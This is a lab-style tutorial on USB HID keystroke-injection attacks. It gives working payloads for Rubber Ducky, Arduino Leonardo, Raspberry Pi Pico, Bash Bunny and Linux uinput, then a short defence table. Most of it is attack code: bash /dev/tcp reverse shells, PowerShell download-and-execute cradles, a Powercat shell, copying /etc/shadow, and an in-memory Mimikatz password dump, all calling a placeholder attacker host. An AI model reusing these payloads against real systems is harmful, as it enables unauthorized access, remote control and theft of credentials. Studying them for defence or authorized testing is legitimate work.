# USB HID Attacks — Rubber Ducky & BadUSB — Lab

## Overview

USB HID (Human Interface Device) attacks make your computer think a USB device is a keyboard. It types keystrokes faster than any human — executing commands, downloading payloads, taking over the machine. All against your **own computer**.

---

## 1. How HID Attacks Work

```
USB Device -> Computer thinks it's a keyboard -> Injects keystrokes -> Executes commands
```

No device drivers needed. No malware warnings. The computer trusts its keyboard.

---

## 2. Rubber Ducky Script (DuckyScript)

### Install Duck Toolkit

```bash
git clone https://github.com/kevthehermit/DuckToolkit.git
cd DuckToolkit
sudo python3 setup.py install
```

### Basic payload — reverse shell (Linux)

```duckyscript
REM Reverse shell (Linux)
DELAY 1000
GUI r
DELAY 500
STRING terminal
ENTER
DELAY 1000
STRING bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
ENTER
```

### Windows — PowerShell download cradle

```duckyscript
REM Download and execute payload (Windows)
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoLogo -NoProfile -Command "IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')"
ENTER
```

### Windows — reverse shell via Powercat

```duckyscript
REM Powercat reverse shell
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoP -NonI -W Hidden -Exec Bypass -C "IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/powercat.ps1');powercat -c YOUR_IP -p 4444 -e cmd"
ENTER
```

### MacOS — reverse shell

```duckyscript
REM MacOS reverse shell
DELAY 1000
GUI SPACE
DELAY 500
STRING terminal
ENTER
DELAY 1000
STRING bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
ENTER
```

### Compile the script

```bash
# Compile DuckyScript to binary with Duck Encoder
java -jar duckencoder.jar -i payload.txt -o inject.bin

# Or use DuckToolkit
python3 DuckToolkit.py -l us -i payload.txt -o inject.bin

# Or use the online encoder at https://payload.hak5.org
```

---

## 3. HID Attack with Arduino Leonardo/Micro

Arduino Leonardo, Micro, and Pro Micro can act as USB HID keyboards natively.

```cpp
// arduino_hid.ino — Arduino Leonardo reverse shell
// Boards: Arduino Leonardo, Micro, or Pro Micro
#include <Keyboard.h>

void setup() {
    // Wait for USB to initialize
    delay(3000);

    Keyboard.begin();

    // Windows: Open Run dialog (Win+R)
    Keyboard.press(KEY_LEFT_GUI);
    Keyboard.press('r');
    Keyboard.releaseAll();
    delay(500);

    // Type PowerShell command
    Keyboard.print("powershell -WindowStyle Hidden -NoP -NonI -Exec Bypass -C \"IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')\"");
    delay(200);

    // Press Enter
    Keyboard.press(KEY_RETURN);
    Keyboard.releaseAll();

    // End — don't loop
    Keyboard.end();
}

void loop() {
    // Empty — we only want to run once
}

// Second example: Linux reverse shell
void setup_linux() {
    delay(3000);
    Keyboard.begin();

    // Ctrl+Alt+T to open terminal (Ubuntu)
    Keyboard.press(KEY_LEFT_CTRL);
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press('t');
    Keyboard.releaseAll();
    delay(1000);

    // Type reverse shell command
    Keyboard.print("bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'");
    delay(200);
    Keyboard.press(KEY_RETURN);
    Keyboard.releaseAll();

    Keyboard.end();
}
```

---

## 4. RPi Pico as USB HID (CircuitPython)

Raspberry Pi Pico with CircuitPython — $4 HID attack platform.

```python
# code.py — RPi Pico HID attack (CircuitPython)
# Copy this to the Pico as code.py
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode
import time
import board
import digitalio

# Set up onboard LED for status
led = digitalio.DigitalInOut(board.LED)
led.direction = digitalio.Direction.OUTPUT
led.value = True  # LED on = running

keyboard = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(keyboard)

# Wait for the target to recognize USB HID
time.sleep(3)

# === WINDOWS PAYLOAD ===
# Open Run
keyboard.send(Keycode.GUI, Keycode.R)
time.sleep(0.5)

# Type PowerShell command
layout.write('powershell -WindowStyle Hidden -NoP -NonI -Exec Bypass -C "IEX(New-Object Net.WebClient).DownloadString(\'http://YOUR_IP/payload.ps1\')"')
time.sleep(0.3)
keyboard.send(Keycode.ENTER)

# === LINUX PAYLOAD (uncomment to use instead) ===
# keyboard.send(Keycode.CONTROL, Keycode.ALT, Keycode.T)
# time.sleep(1)
# layout.write("bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'")
# keyboard.send(Keycode.ENTER)

led.value = False  # LED off = done

# Keep alive
while True:
    time.sleep(1)
```

---

## 5. Bash Bunny — Advanced HID Attack

The Bash Bunny by Hak5 supports multiple attack modes and payload switching.

### Payload — Linux cred harvester

```bash
#!/bin/bash
# payload.txt for Bash Bunny — Switch 1 position
LED R G 100

# Switch to HID + Storage mode
ATTACKMODE HID STORAGE
sleep 2

# Mount storage on target
LED R 100

# Quick Linux enumeration
QUACK GUI r
QUACK DELAY 500
QUACK STRING gnome-terminal
QUACK ENTER
QUACK DELAY 1000

# Copy credentials to Bunny storage
QUACK STRING sudo cp /etc/passwd /media/bashbunny/loot/passwd.txt
QUACK ENTER
QUACK DELAY 500
QUACK STRING sudo cp /etc/shadow /media/bashbunny/loot/shadow.txt
QUACK ENTER
QUACK DELAY 500

# System enum
QUACK STRING hostname > /media/bashbunny/loot/hostname.txt
QUACK ENTER
QUACK DELAY 200
QUACK STRING ifconfig > /media/bashbunny/loot/ifconfig.txt
QUACK ENTER
QUACK DELAY 200
QUACK STRING whoami > /media/bashbunny/loot/user.txt
QUACK ENTER
QUACK DELAY 200

# Close terminal (cleanup)
QUACK STRING exit
QUACK ENTER

LED G 1000
```

### Payload — Windows Mimikatz dump

```bash
#!/bin/bash
# payload.txt for Bash Bunny — Switch 2 position
LED R G 100

ATTACKMODE HID STORAGE

# Wait for driver install
sleep 3

# Copy tools from Bunny to target
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -WindowStyle Hidden
QUACK ENTER
QUACK DELAY 2000

# Download and execute Mimikatz in memory
QUACK STRING IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/Invoke-Mimikatz.ps1'); Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"' > $env:TEMP\creds.txt
QUACK ENTER
QUACK DELAY 5000

# Exfiltrate results to Bunny
QUACK STRING copy $env:TEMP\creds.txt D:\loot\creds.txt
QUACK ENTER
QUACK DELAY 500

QUACK STRING exit
QUACK ENTER

LED G 1000
```

---

## 6. Software USB HID Emulation (Linux uinput)

If you have root, emulate a keyboard without physical hardware.

```bash
# Install uinput Python module
sudo pip install python-uinput
# Or: sudo apt install python3-uinput
```

### Linux uinput keyboard emulation

```python
#!/usr/bin/env python3
# uinput_hid.py — Software keyboard emulation via uinput
import uinput
import time
import sys

# Create virtual keyboard device with common keys
device = uinput.Device([
    uinput.KEY_A, uinput.KEY_B, uinput.KEY_C, uinput.KEY_D, uinput.KEY_E,
    uinput.KEY_F, uinput.KEY_G, uinput.KEY_H, uinput.KEY_I, uinput.KEY_J,
    uinput.KEY_K, uinput.KEY_L, uinput.KEY_M, uinput.KEY_N, uinput.KEY_O,
    uinput.KEY_P, uinput.KEY_Q, uinput.KEY_R, uinput.KEY_S, uinput.KEY_T,
    uinput.KEY_U, uinput.KEY_V, uinput.KEY_W, uinput.KEY_X, uinput.KEY_Y,
    uinput.KEY_Z,
    uinput.KEY_1, uinput.KEY_2, uinput.KEY_3, uinput.KEY_4, uinput.KEY_5,
    uinput.KEY_6, uinput.KEY_7, uinput.KEY_8, uinput.KEY_9, uinput.KEY_0,
    uinput.KEY_SPACE, uinput.KEY_ENTER, uinput.KEY_BACKSPACE,
    uinput.KEY_LEFTSHIFT, uinput.KEY_RIGHTSHIFT,
    uinput.KEY_LEFTCTRL, uinput.KEY_LEFTALT,
    uinput.KEY_LEFTMETA,  # Windows/Super key
    uinput.KEY_TAB, uinput.KEY_DOT, uinput.KEY_SLASH,
    uinput.KEY_SEMICOLON, uinput.KEY_APOSTROPHE,
    uinput.KEY_MINUS, uinput.KEY_EQUAL,
    uinput.KEY_LEFTBRACE, uinput.KEY_RIGHTBRACE,
])

time.sleep(3)  # Switch to target window

# Map characters to uinput key codes
# This is simplified — a real implementation would handle shift states
char_map = {
    'a': uinput.KEY_A, 'b': uinput.KEY_B, 'c': uinput.KEY_C,
    'd': uinput.KEY_D, 'e': uinput.KEY_E, 'f': uinput.KEY_F,
    'g': uinput.KEY_G, 'h': uinput.KEY_H, 'i': uinput.KEY_I,
    'j': uinput.KEY_J, 'k': uinput.KEY_K, 'l': uinput.KEY_L,
    'm': uinput.KEY_M, 'n': uinput.KEY_N, 'o': uinput.KEY_O,
    'p': uinput.KEY_P, 'q': uinput.KEY_Q, 'r': uinput.KEY_R,
    's': uinput.KEY_S, 't': uinput.KEY_T, 'u': uinput.KEY_U,
    'v': uinput.KEY_V, 'w': uinput.KEY_W, 'x': uinput.KEY_X,
    'y': uinput.KEY_Y, 'z': uinput.KEY_Z,
    '0': uinput.KEY_0, '1': uinput.KEY_1, '2': uinput.KEY_2,
    '3': uinput.KEY_3, '4': uinput.KEY_4, '5': uinput.KEY_5,
    '6': uinput.KEY_6, '7': uinput.KEY_7, '8': uinput.KEY_8,
    '9': uinput.KEY_9,
    ' ': uinput.KEY_SPACE, '\n': uinput.KEY_ENTER,
    '.': uinput.KEY_DOT, '/': uinput.KEY_SLASH,
    '-': uinput.KEY_MINUS, '=': uinput.KEY_EQUAL,
}

def type_string(text):
    for char in text:
        key = char_map.get(char.lower())
        if key:
            # Check if we need shift
            if char.isupper() or char in '!@#$%^&*()_+{}|:"<>?':
                device.emit(uinput.KEY_LEFTSHIFT, 1)  # Press shift

            device.emit(key, 1)  # Press key
            device.emit(key, 0)  # Release key

            if char.isupper() or char in '!@#$%^&*()_+{}|:"<>?':
                device.emit(uinput.KEY_LEFTSHIFT, 0)  # Release shift

            time.sleep(0.01)  # Small delay between keystrokes

def type_combo(keys):
    """Press and release a key combination"""
    for key in keys:
        device.emit(key, 1)
        time.sleep(0.05)
    for key in reversed(keys):
        device.emit(key, 0)
        time.sleep(0.05)

# Example: Open terminal and run command
print("[*] Typing in 3 seconds — switch to target window!")
time.sleep(3)

# Ctrl+Alt+T — open terminal
type_combo([uinput.KEY_LEFTCTRL, uinput.KEY_LEFTALT, uinput.KEY_T])
time.sleep(1)

# Type command
type_string("bash -c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'")
time.sleep(0.3)
device.emit(uinput.KEY_ENTER, 1)
device.emit(uinput.KEY_ENTER, 0)

print("[+] Done")
```

---

## 7. OMG Cable — HID in a Charging Cable

The OMG Cable looks like a normal phone charging cable but contains a hidden HID attack platform with WiFi.

### Payload deployment (via web interface)

```
1. Plug OMG Cable into power (not target yet)
2. Connect to WiFi AP: O.MG_Cable_XXXX
3. Navigate to http://192.168.4.1
4. Upload Duckyscript payload via web UI
5. Plug cable into target — payload executes automatically
6. Cable can also act as keylogger (exfiltrate keystrokes over WiFi)
```

---

## 8. Full Lab Script

```bash
#!/bin/bash
# usb_hid_lab.sh — USB HID attacks lab

echo "========================================="
echo "USB HID Attacks Lab"
echo "========================================="

# 1. Create a DuckyScript payload
echo ""
echo "[1] Creating DuckyScript payload..."
cat > /tmp/rubber_ducky.txt << 'DUCKEOF'
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoP -NonI -W Hidden -Exec Bypass -C "whoami"
ENTER
DUCKEOF
echo "  Payload: /tmp/rubber_ducky.txt"
cat -n /tmp/rubber_ducky.txt

# 2. Check for Duck Encoder
echo ""
echo "[2] Duck Encoder check:"
if command -v java &>/dev/null; then
    if [ -f duckencoder.jar ]; then
        java -jar duckencoder.jar -i /tmp/rubber_ducky.txt -o /tmp/inject.bin 2>/dev/null && \
          echo "  Compiled: /tmp/inject.bin" || echo "  Download: https://github.com/hak5/usb-rubber-ducky"
    else
        echo "  duckencoder.jar not found — download from Hak5 GitHub"
    fi
else
    echo "  Java not found — Duck Encoder requires Java"
fi

# 3. Generate Arduino sketch
echo ""
echo "[3] Arduino Leonardo sketch:"
cat > /tmp/hid_arduino.ino << 'ARDUEOF'
#include <Keyboard.h>
void setup() {
  delay(3000);
  Keyboard.begin();
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  Keyboard.releaseAll();
  delay(500);
  Keyboard.print("powershell -WindowStyle Hidden -NoP -Exec Bypass -C \"whoami\"");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  Keyboard.end();
}
void loop() {}
ARDUEOF
echo "  Sketch: /tmp/hid_arduino.ino"

# 4. Check uinput
echo ""
echo "[4] Linux uinput status:"
if lsmod | grep -q uinput; then
    echo "  uinput module loaded"
else
    echo "  Load with: sudo modprobe uinput"
fi

python3 -c "import uinput; print('  python-uinput installed')" 2>/dev/null || \
  echo "  Install: pip install python-uinput && sudo modprobe uinput"

# 5. Hardware comparison
echo ""
echo "[5] Hardware options:"
cat << 'HWEOF'
  Arduino Leonardo    — $5-10    (C++ programmable, basic HID)
  Arduino Pro Micro   — $3-5     (smaller, same ATmega32U4)
  RPi Pico            — $4       (CircuitPython, easy reprogramming)
  Rubber Ducky        — $60      (encrypted payloads, microSD)
  Bash Bunny          — $120     (multi-mode, file exfiltration)
  OMG Cable           — $80-120  (hidden in charging cable, WiFi)
  Digispark ATTiny85  — $2       (cheapest, limited memory)
HWEOF

echo ""
echo "[+] Lab complete."
```

---

## HID Attack Comparison

| Device | Price | Speed | Storage | Features |
|---|---|---|---|---|
| Arduino Leonardo | $5-10 | Fast | None | Simple, cheap, C++ |
| Arduino Pro Micro | $3-5 | Fast | None | Tiny form factor |
| RPi Pico | $4 | Fast | 2MB flash | CircuitPython — easy to program |
| Digispark ATTiny85 | $2 | Moderate | 8KB | Cheapest option |
| Rubber Ducky | $60 | Very fast | microSD | Encrypted payloads, fast typing |
| Bash Bunny | $120 | Fast | Full storage | Multi-mode, exfiltration, multiple payloads |
| OMG Cable | $80-120 | Fast | Internal | Hidden in charging cable, WiFi control |

---

## Defense Against HID Attacks

| Defense | How it works |
|---|---|
| **Screen lock with short timeout** | Require password when screen locks — stops plug-and-pwn |
| **USB device whitelisting** | Only allow known USB VID/PID combinations |
| **Disable unused USB ports** | Physically disconnect or disable in BIOS |
| **USBGuard** (Linux) | Block/allow USB devices by policy (allow keyboard VID/PID you own) |
| **Group Policy** (Windows) | Block all HID devices except specific keyboard/mouse models |
| **Physical port locks/blockers** | USB port physical blockers prevent insertion |
| **Epoxy in unused ports** | Permanent solution — fill ports with epoxy |
| **End-user training** | Don't plug in unknown USB devices (including "found" flash drives) |
| **UEFI/BIOS passwords** | Prevent booting from USB |
| **Keyboard detection rate monitoring** | Detect >300 WPM typing (human impossible) |

---

## Security Notes

- **A USB device can be any HID device** — that "charging cable" types at 1000 WPM
- **HID attacks bypass all software security** — you can't patch against a keyboard
- **Lock your screen** before walking away — it's the only defense that works everywhere
- After this lab: disable autorun, enable USBGuard, and never plug unknown USB devices into your machine
